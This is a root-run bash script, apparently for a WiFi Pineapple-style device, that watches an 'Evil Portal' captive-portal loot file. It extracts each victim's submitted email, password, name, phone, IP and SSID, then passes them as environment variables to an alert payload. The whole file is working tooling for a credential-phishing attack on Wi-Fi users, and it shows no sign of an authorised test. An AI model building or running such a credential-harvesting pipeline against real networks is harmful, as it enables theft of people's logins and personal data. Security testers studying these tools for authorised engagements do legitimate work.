#!/bin/bash
# Evil Portal creds alert dispatcher.
# Runs as root (started by procd). Watches the portal loot file and, when the
# vendor Evil Portal module records a new submission, fires every ENABLED alert
# payload in this event folder exactly the way pineapd fires the built-in alert
# events: sets $_ALERT + $_PAYLOAD_HOME + $_ALERT_PORTAL_* and runs payload.sh.

SINK="/root/logs/credentials.json"
# The handler lives under the handshake_captured category so it shows in the
# Alerts dashboard. We run ONLY our handler, and only when it is enabled there
# (no DISABLED. prefix) so the UI toggle controls portal alerts too.
HANDLER_CAT="/root/payloads/alerts/handshake_captured"
HANDLER_NAME="evil_portal_creds"
POLL=2

mkdir -p /root/logs
[ -f "$SINK" ] || : > "$SINK"
BASE=$(wc -c < "$SINK" 2>/dev/null || echo 0); [ -z "$BASE" ] && BASE=0

getf(){ printf '%s\n' "$1" | grep -a -m1 -iE "^$2[[:space:]]*[:=]" | sed -E "s/^[^:=]*[:=][[:space:]]*//"; }

fire(){
  local blk="$1" email pass name phone ip ssid
  email=$(getf "$blk" email); pass=$(getf "$blk" password)
  name=$(getf "$blk" name);   phone=$(getf "$blk" phone); ip=$(getf "$blk" ip)
  ssid=$(getf "$blk" ssid)
  if [ -z "$email$pass$name" ] && printf '%s' "$blk" | grep -q '"fields"'; then
    email=$(printf '%s' "$blk" | jq -r '.fields.email // empty' 2>/dev/null)
    pass=$(printf '%s'  "$blk" | jq -r '.fields.password // empty' 2>/dev/null)
    name=$(printf '%s'  "$blk" | jq -r '.fields.fullname // .fields.name // empty' 2>/dev/null)
    phone=$(printf '%s' "$blk" | jq -r '.fields.phone // empty' 2>/dev/null)
    ip=$(printf '%s'    "$blk" | jq -r '.ip // empty' 2>/dev/null)
  fi
  export _ALERT="evil_portal_credentials"
  export _ALERT_PORTAL_EMAIL="$email" _ALERT_PORTAL_PASSWORD="$pass" \
         _ALERT_PORTAL_NAME="$name" _ALERT_PORTAL_PHONE="$phone" \
         _ALERT_PORTAL_IP="$ip" _ALERT_PORTAL_SSID="$ssid" \
         _ALERT_PORTAL_SUMMARY="portal capture ${email:-?}"
  # Run our handler only if it is enabled in the Alerts UI (not DISABLED.-prefixed).
  local d="$HANDLER_CAT/$HANDLER_NAME"
  [ -d "$d" ] && [ -f "$d/payload.sh" ] || return 0
  export _PAYLOAD_HOME="$d/"
  ( cd "$d" && /bin/bash payload.sh )
}

while true; do
  NOW=$(wc -c < "$SINK" 2>/dev/null || echo 0); [ -z "$NOW" ] && NOW=0
  [ "$NOW" -lt "$BASE" ] && BASE=$NOW   # loot cleared/rotated: reset, don't fire
  if [ "$NOW" -gt "$BASE" ]; then
    NEW=$(tail -c +$((BASE+1)) "$SINK" 2>/dev/null)
    BASE=$NOW
    BLK=$(printf '%s' "$NEW" | awk 'BEGIN{RS="";ORS=""}{b=$0}END{print b}')
    [ -n "$BLK" ] || BLK="$NEW"
    fire "$BLK"
  fi
  sleep "$POLL"
done
